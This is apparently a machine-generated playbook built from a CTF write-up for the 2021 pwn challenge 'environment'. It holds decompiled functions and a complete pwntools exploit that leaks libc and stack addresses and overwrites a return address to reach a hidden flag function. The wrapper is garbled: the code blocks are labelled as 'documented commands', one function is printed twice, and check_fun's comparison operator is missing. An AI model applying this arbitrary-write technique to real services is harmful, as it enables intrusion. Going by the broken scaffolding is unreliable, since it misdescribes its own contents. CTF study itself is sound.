# environment

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-852A4209EC747F80`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/environment/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/environment/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for environment.

## Concept

This challenge was a very good and like the previous one harvester required us to fullfil some of the constraints, well, it has all the protections enabled just NO PIE. Now, there was 2 usual functionalities given to us, being the plant and recycle, so let's reverse engineer the binary and see the underlying logic:- The recycle function calls the form depending on what options we choose from the given two, during the form function call, we can see it does check_fun on the global variable rec_count. Let's check the check_fun:- So, it peforms the check, given the first argument it calls the exit if the variable being compared is less than 0 or more than 11. This might become an issue for later

## Objective

Reproduce the documented solution for environment and recover the flag.

## Prerequisites

- Last pwn challenge released on the second, by the time I get to know there was a new pwn challenge there was already a number of solves on it.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
unsigned __int64 __fastcall recycle(__int64 a1, __int64 a2, int a3, int a4, int a5, int a6)
{
  int v6; // edx
  int v7; // ecx
  int v8; // er8
  int v9; // er9
  int v11; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v12; // [rsp+8h] [rbp-8h]

  v12 = __readfsqword(0x28u);
  v11 = 0;
  color((unsigned int)&unk_401B10, (unsigned int)"cyan", a3, a4, a5, a6);
  printf("> ");
  __isoc99_scanf(&unk_401B78, &v11);
  check_fun((unsigned int)rec_count);
  if ( v11 == 1 || v11 == 2 )
    form();
  else
    color((unsigned int)"Invalid option!\nWe are doomed!\n", (unsigned int)"red", v6, v7, v8, v9);
  return __readfsqword(0x28u) ^ v12;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
unsigned __int64 __fastcall check_fun(int a1, __int64 a2, int a3, int a4, int a5, int a6)
{
  unsigned __int64 v7; // [rsp+18h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  if ( a1  11 )
  {
    color(
      (unsigned int)"We have plenty of this already.\nThanks for your help!\n",
      (unsigned int)"green",
      a3,
      a4,
      a5,
      a6);
    exit(1);
  }
  return __readfsqword(0x28u) ^ v7;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
unsigned __int64 __fastcall form(__int64 a1, __int64 a2, int a3, int a4, int a5, int a6)
{
  int v6; // edx
  int v7; // ecx
  int v8; // er8
  int v9; // er9
  char *s; // [rsp+0h] [rbp-30h]
  int buf; // [rsp+Ch] [rbp-24h] BYREF
  char nptr[24]; // [rsp+10h] [rbp-20h] BYREF
  unsigned __int64 v14; // [rsp+28h] [rbp-8h]

  v14 = __readfsqword(0x28u);
  buf = 0;
  color((unsigned int)"Is this your first time recycling? (y/n)\n> ", (unsigned int)"magenta", a3, a4, a5, a6);
  read(0, &buf, 3uLL);
  putchar(10);
  if ( (_BYTE)buf == 110 || (_BYTE)buf == 78 )
    ++rec_count;
  if ( rec_count > 4 )
  {
    if ( rec_count > 9 )
    {
      if ( rec_count == 10 )
      {
        color(
          (unsigned int)"You have recycled 10 times! Feel free to ask me whatever you want.\n> ",
          (unsigned int)"cyan",
          v6,
          v7,
          v8,
          v9);
        read(0, nptr, 0x10uLL);
        s = (char *)strtoull(nptr, 0LL, 0);
        puts(s);
      }
    }
    else
    {
      color(
        (unsigned int)"You have already recycled at least 5 times! Please accept this gift: ",
        (unsigned int)"magenta",
        v6,
        v7,
        v8,
        v9);
      printf("[%p]\n", &printf);
    }
  }
  else
  {
    color(
      (unsigned int)"Thank you very much for participating in the recycling program!\n",
      (unsigned int)"magenta",
      v6,
      v7,
      v8,
      v9);
  }
  return __readfsqword(0x28u) ^ v14;
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```c
unsigned __int64 __fastcall plant(__int64 a1, __int64 a2, int a3, int a4, int a5, int a6)
{
  int v6; // edx
  int v7; // ecx
  int v8; // er8
  int v9; // er9
  int v10; // edx
  int v11; // ecx
  int v12; // er8
  int v13; // er9
  _QWORD *v15; // [rsp+0h] [rbp-50h]
  char buf[32]; // [rsp+10h] [rbp-40h] BYREF
  char nptr[24]; // [rsp+30h] [rbp-20h] BYREF
  unsigned __int64 v18; // [rsp+48h] [rbp-8h]

  v18 = __readfsqword(0x28u);
  check_fun(rec_count, a2, a3, a4, a5, a6);
  color((unsigned int)&unk_401A58, (unsigned int)"green", v6, v7, v8, v9);
  printf("> ");
  read(0, buf, 0x10uLL);
  v15 = (_QWORD *)strtoull(buf, 0LL, 0);
  putchar(10);
  color((unsigned int)"Where do you want to plant?\n1. City\n2. Forest\n", (unsigned int)"green", v10, v11, v12, v13);
  printf("> ");
  read(0, nptr, 0x10uLL);
  puts("Thanks a lot for your contribution!");
  *v15 = strtoull(nptr, 0LL, 0);
  rec_count = 22;
  return __readfsqword(0x28u) ^ v18;
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```c
unsigned __int64 __fastcall plant(__int64 a1, __int64 a2, int a3, int a4, int a5, int a6)
{
  int v6; // edx
  int v7; // ecx
  int v8; // er8
  int v9; // er9
  int v10; // edx
  int v11; // ecx
  int v12; // er8
  int v13; // er9
  _QWORD *v15; // [rsp+0h] [rbp-50h]
  char buf[32]; // [rsp+10h] [rbp-40h] BYREF
  char nptr[24]; // [rsp+30h] [rbp-20h] BYREF
  unsigned __int64 v18; // [rsp+48h] [rbp-8h]

  v18 = __readfsqword(0x28u);
  check_fun(rec_count, a2, a3, a4, a5, a6);
  color((unsigned int)&unk_401A58, (unsigned int)"green", v6, v7, v8, v9);
  printf("> ");
  read(0, buf, 0x10uLL);
  v15 = (_QWORD *)strtoull(buf, 0LL, 0);
  putchar(10);
  color((unsigned int)"Where do you want to plant?\n1. City\n2. Forest\n", (unsigned int)"green", v10, v11, v12, v13);
  printf("> ");
  read(0, nptr, 0x10uLL);
  puts("Thanks a lot for your contribution!");
  *v15 = strtoull(nptr, 0LL, 0);
  rec_count = 22;
  return __readfsqword(0x28u) ^ v18;
}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```py
from pwn import *

def recycle():
	p.sendlineafter("> ", "2")
	p.sendlineafter("> ", "2")
	p.sendlineafter("> ", "N")

def plant(where, what):
	p.sendlineafter("> ", "1")
	p.sendlineafter("> ", str(where))
	p.sendlineafter("> ", str(what))

p = remote("{target_ip}", 31886)
elf = ELF("environment")
libc = elf.libc

'''
Make rec_count 5 and get the printf@libc address
'''

for i in range(5):
	recycle()
p.recvuntil("0x")
libc.address = int(p.recvline().strip().replace(b"]", b""), 16) - libc.symbols['printf']
log.info(f"LIBC:   {hex(libc.address)}")

'''
Now, make the rec_count to 5 and leak the stack address by arbitrary read from the environ@libc
'''

for i in range(5):
	recycle()
p.sendlineafter("> ", str(libc.symbols['environ']))
p.recv(7)
stack = u64(p.recv(6).ljust(8, b"\x00"))
log.info(f"STACK:  {hex(stack)}")

ret = stack - 0x120 # return address
log.info(f"RET  :  {hex(ret)}")

'''
Overwrite the return_address with the hidden_resources to get the flag
'''
plant(ret, elf.symbols['hidden_resources'])
p.interactive()
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/environment/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/environment/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
